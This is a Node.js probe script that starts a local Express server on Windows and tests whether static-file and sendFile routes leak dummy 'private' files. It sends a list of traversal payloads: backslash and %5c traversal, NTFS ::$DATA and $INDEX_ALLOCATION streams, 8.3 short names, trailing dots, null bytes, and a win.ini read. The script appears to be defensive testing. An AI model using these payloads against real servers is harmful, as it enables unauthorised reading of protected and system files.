// Exploration only: what the file system and the shell of Windows do. Not kept.
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, realpathSync, symlinkSync, writeFileSync } from "node:fs";
import http from "node:http";
import { createRequire } from "node:module";
import net from "node:net";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";

const sh = (line, cwd) => {
  const r = spawnSync(line, { shell: true, cwd, encoding: "utf8" });
  return `${r.status} ${JSON.stringify((r.stdout + r.stderr).trim().slice(0, 300))}`;
};
for (const root of [tmpdir(), "D:\\", "C:\\"]) {
  let dir;
  try {
    dir = mkdtempSync(join(root, "airverse-probe-"));
  } catch (e) {
    console.log(root, e.message);
    continue;
  }
  console.log(`== ${dir}`);
  for (const f of ["private", "confidential", "public", "my private files"])
    mkdirSync(join(dir, "www", f), { recursive: true });
  for (const f of [
    "private/secret.txt",
    "confidential/secret.txt",
    "private/salary-overview.txt",
    "public/a.txt",
    "my private files/secret.txt",
  ])
    writeFileSync(join(dir, "www", f), `SECRET ${f}`);
  console.log(sh("dir /x www", dir));
  writeFileSync(join(dir, "package.json"), '{"name":"x","private":true}');
  sh("npm install --no-audit --no-fund express@5", dir);
  const express = createRequire(join(dir, "x.js"))("express");
  const app = express();
  app.use("/files", express.static(join(dir, "www")));
  app.get("/send/:name", (req, res) => res.sendFile(join(dir, "www", "private", req.params.name)));
  const server = http.createServer(app);
  await new Promise((d) => server.listen(0, "127.0.0.1", d));
  const get = (target) =>
    new Promise((done) => {
      const s = net.connect(server.address().port, "127.0.0.1", () =>
        s.write(`GET ${target} HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n`),
      );
      let t = "";
      s.on("data", (c) => {
        t += c;
      });
      s.on("close", () => done(`${t.slice(9, 12)} ${t.includes("SECRET") ? "SERVED" : ""}`));
      s.on("error", () => done("error"));
    });
  for (const t of [
    "/files/private/secret.txt",
    "/files/PRIVATE/secret.txt",
    "/files/private%5csecret.txt",
    "/files/private\\secret.txt",
    "/files\\private\\secret.txt",
    "/files/public%5c..%5cprivate%5csecret.txt",
    "/files/public/..%5cprivate/secret.txt",
    "/files/private./secret.txt",
    "/files/private%20/secret.txt",
    "/files/private/secret.txt.",
    "/files/private/secret.txt%20",
    "/files/private/secret.txt::$DATA",
    "/files/private/secret.txt::%24data",
    "/files/private::$INDEX_ALLOCATION/secret.txt",
    "/files/private:$I30:$INDEX_ALLOCATION/secret.txt",
    "/files/confid~1/secret.txt",
    "/files/CONFID~1/secret.txt",
    "/files/private/salary~1.txt",
    "/files/mypriv~1/secret.txt",
    "/files/private/secret.txt/",
    "/files/private/secret%2etxt",
    "/files/private/%73ecret.txt",
    "/files/priv%C4%B1te/secret.txt",
    "/files/private/secret.txt%00",
    "/files/private/%20secret.txt",
    "/files/private/sec<et.txt",
    "/files/private/secret.tx%3f",
    "/files/con",
    "/files/nul",
    "/files/%5c%5c.%5cC:%5cWindows%5cwin.ini",
    "/send/secret.txt",
    "/send/secret.txt::$DATA",
    "/send/..%5cconfidential%5csecret.txt",
    "/send/salary~1.txt",
  ])
    console.log(`${t}  ->  ${await get(t)}`);
  server.close();
  server.closeAllConnections();
}
